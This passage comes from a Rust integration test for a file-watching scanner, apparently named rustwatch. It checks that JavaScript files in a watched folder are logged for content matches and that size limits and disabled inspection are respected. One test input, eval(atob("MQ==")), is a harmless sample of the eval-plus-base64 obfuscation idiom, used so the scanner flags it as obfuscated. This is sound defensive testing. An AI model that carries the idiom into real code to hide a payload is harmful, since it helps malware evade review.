    let child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&config_path)
        .stdout(Stdio::null())
        .stderr(Stdio::from(stderr))
        .spawn()
        .expect("spawn");
    let guard = ChildGuard(child);
    wait_watches_ready(&watched, &log_path);
    // Helper reads parsed log events.
    let events = || -> Vec<serde_json::Value> {
        fs::read_to_string(&log_path)
            .map(|text| {
                text.lines()
                    .filter_map(|line| serde_json::from_str::<serde_json::Value>(line).ok())
                    .collect()
            })
            .unwrap_or_default()
    };
    // Helper counts content events for a path.
    let content_count = |path: &Path| {
        events()
            .iter()
            .filter(|event| event["event"] == "content_match" && event["path"] == pstr(path))
            .count()
    };
    let created = watched.join("created.js");
    fs::write(&created, b"const n = 1;").expect("create js");
    assert!(wait_until(Duration::from_secs(4), || {
        content_count(&created) == 1
    }));
    // Moved-in file follows new-file inspection policy.
    let staging = root.join("staging.js");
    fs::write(&staging, b"export default x => x + 1").expect("staging");
    let incoming = watched.join("incoming.js");
    fs::rename(&staging, &incoming).expect("move in");
    assert!(wait_until(Duration::from_secs(4), || {
        content_count(&incoming) == 1
    }));
    // Exact limit scans; one byte over skips content scanning.
    let mut exact = b"console.log(42)".to_vec();
    exact.resize(64, b' ');
    let limit_ok = watched.join("limit-ok.js");
    fs::write(&limit_ok, &exact).expect("exact limit");
    let mut over = exact.clone();
    over.push(b' ');
    let limit_over = watched.join("limit-over.js");
    fs::write(&limit_over, &over).expect("over limit");
    assert!(wait_until(Duration::from_secs(4), || {
        content_count(&limit_ok) == 1
    }));
    thread::sleep(Duration::from_millis(150));
    assert_eq!(content_count(&limit_over), 0);
    // Later edit emits code + obfuscated reasons without filename match.
    fs::write(&created, b"eval(atob(\"MQ==\"))").expect("edit");
    assert!(wait_until(Duration::from_secs(4), || {
        events().iter().any(|event| {
            event["event"] == "content_match"
                && event["path"] == pstr(&created)
                && event["reasons"]
                    .as_array()
                    .map(|items| {
                        items.iter().any(|item| item == "javascript:code_detected")
                            && items.iter().any(|item| item == "javascript:obfuscated")
                    })
                    .unwrap_or(false)
        })
    }));
    let all = events();
    assert_eq!(
        all.iter()
            .filter(|event| event["event"] == "content_match" && event["path"] == pstr(&created))
            .count(),
        2
    );
    assert!(!all.iter().any(|event| {
        event["event"] == "filename_match"
            && (event["path"] == pstr(&created) || event["path"] == pstr(&incoming))
    }));
    assert!(fs::read_to_string(&stderr_path)
        .unwrap_or_default()
        .contains("skipping scan"));
    drop(guard);
    // Disabled inspection produces no content event for JavaScript files.
    let disabled_root = temp_dir("js-disabled");
    let disabled_watch = disabled_root.join("watched");
    fs::create_dir_all(&disabled_watch).expect("disabled root");
    let disabled_log = disabled_root.join("events.jsonl");
    let disabled_cfg = disabled_root.join("config.json");
    let disabled_config = format!(
        r#"{{
          "watch": [{{
            "path": "{}",
            "match_extensions": ["php"],
            "inspect_new_file_contents": false,
            "watch_modifications": false,
            "inspect_modified_file_contents": false,
            "scanners": ["javascript"]
          }}],
          "log_file": "{}"
        }}"#,
        disabled_watch.display(),
        disabled_log.display()
    );
    fs::write(&disabled_cfg, disabled_config).expect("disabled config");
    let disabled_child = Command::new(env!("CARGO_BIN_EXE_rustwatch"))
        .arg("--config")
        .arg(&disabled_cfg)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn disabled");
    let disabled_guard = ChildGuard(disabled_child);
    wait_watches_ready(&disabled_watch, &disabled_log);
    let hidden = disabled_watch.join("hidden.js");
    fs::write(&hidden, b"console.log(42)").expect("hidden js");
    thread::sleep(Duration::from_millis(250));
    let disabled_events = fs::read_to_string(&disabled_log).unwrap_or_default();
    assert!(!disabled_events.contains(&pstr(&hidden)));
    drop(disabled_guard);
    fs::remove_dir_all(root).ok();
    fs::remove_dir_all(disabled_root).ok();
}
